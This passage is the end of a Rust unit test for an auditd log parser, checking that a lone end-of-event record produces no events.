        // A lone end-of-event marker makes no event.
        assert!(
            AuditdParser
                .parse("audit", "type=EOE msg=audit(1796180600.000:80): ")
                .unwrap()
                .is_empty()
        );
    }
}
